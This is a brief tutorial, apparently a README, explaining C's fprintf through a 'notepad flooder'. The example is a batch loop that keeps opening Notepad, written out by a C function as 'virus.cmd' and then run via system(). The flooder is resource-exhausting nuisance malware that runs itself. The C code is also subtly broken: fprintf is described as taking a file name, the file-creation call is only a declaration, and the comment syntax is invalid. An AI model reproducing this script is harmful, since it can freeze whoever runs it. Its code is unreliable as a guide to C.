# THEORY
`fprintf(file_name, "DATA TO BE PRINTED");`

`fprintf` is used to edit a file, Arguents contains : 
## FILE_NAME :

 Here file name is used with or without address (if file is in same directory as  the code is in) of the file to be edited.


## "DATA" :

 After describing the filename, data which is to be printed is provided in " ", printing is same as you print any dta in console, some things which are needed to be changed from normal lines to format : 

**enter** is changed to **\n**

** \ ** is changed to ** \\\ **

**"** is changed to **\\"** 

**%** is changed to **%%**

# IMPLEMENTATION
For example, let's take a simple example of notepad flooder.
FILE of notepad flooder must look like this : 
 
`@echo off`

`:x`

`start notepad`

`goto x`


To create and print the data in a file we create a function for the tool : 

`void notepad(){`

`void createcmd();`      \\\TO CREATE A FILE "VIRUS.CMD"

`fprintf(f, "@echo off\n:x\nstart notepad\ngoto x");`     \\\TO PRINT THE DATA INTO THE FILE

`fclose(f);` \\\TO CLOSE THE OPENED FILE BEFORE EXECUTION

`system("virus.cmd"); `    \\\EXECUTION OF FILE

`}`